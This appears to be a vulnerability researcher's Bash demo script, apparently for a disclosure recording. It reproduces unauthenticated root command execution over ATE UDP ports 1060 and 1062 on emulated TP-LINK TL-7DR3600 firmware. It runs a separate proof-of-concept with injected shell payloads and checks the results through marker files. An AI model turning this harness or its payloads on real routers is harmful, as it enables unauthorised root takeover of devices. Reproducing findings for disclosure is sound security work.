#!/bin/bash
# F-08 复现演示脚本（录屏用）
# TL-7DR3600 V2.0 1.0.6 — ATE UDP 1060/1062 未鉴权 root 命令执行
set -u
R=/home/kali/fw/rootfs
line() { printf '\n========== %s ==========\n' "$*"; }

line "0. Target: TP-LINK TL-7DR3600 (emulated firmware 1.0.6)"
grep -E 'fullName|modelName' "$R/conf/oem.xml"

line "1. ATE config (UDP ports)"
grep -n 'ate_server_port' "$R/conf/radioExtra.cap"

line "2. Start dms (clean) & verify listeners"
bash /home/kali/fw/restart_clean.sh && echo "restart OK"
for i in $(seq 1 80); do ss -lun 2>/dev/null | grep -q ':1060 ' && break; sleep 0.25; done
ss -lun | grep -E ':1060|:1062'
ps -eo user,pid,cmd | grep '[q]emu-arm-static /bin/dms'

echo -n "ATE worker warm-up "; for i in $(seq 1 25); do echo -n "."; sleep 1; done; echo " ready"

line "3. Positive: UDP 1060 -> command exec as root"
rm -f "$R/tmp/f08_uid_1060"
python3 /home/kali/fw/poc_F08.py --target 127.0.0.1:1060 \
  --payload 'echo read; /bin/busybox id > /tmp/f08_uid_1060' \
  --marker-file "$R/tmp/f08_uid_1060" --wait 15
echo "--- cat $R/tmp/f08_uid_1060 ---"
cat "$R/tmp/f08_uid_1060"

line "4. Positive: UDP 1062 -> command exec as root"
rm -f "$R/tmp/f08_uid_1062"
python3 /home/kali/fw/poc_F08.py --target 127.0.0.1:1062 \
  --payload 'echo read; /bin/busybox id > /tmp/f08_uid_1062' \
  --marker-file "$R/tmp/f08_uid_1062" --wait 15
echo "--- cat $R/tmp/f08_uid_1062 ---"
cat "$R/tmp/f08_uid_1062"

line "5. Negative control: UDP 1061 (not listening)"
rm -f "$R/tmp/f08_ctl_1061"
python3 /home/kali/fw/poc_F08.py --target 127.0.0.1:1061 \
  --payload 'echo read; touch /tmp/f08_ctl_1061' \
  --marker-file "$R/tmp/f08_ctl_1061" --wait 3
echo "(expected FAIL, exit=$?)"

line "Done"
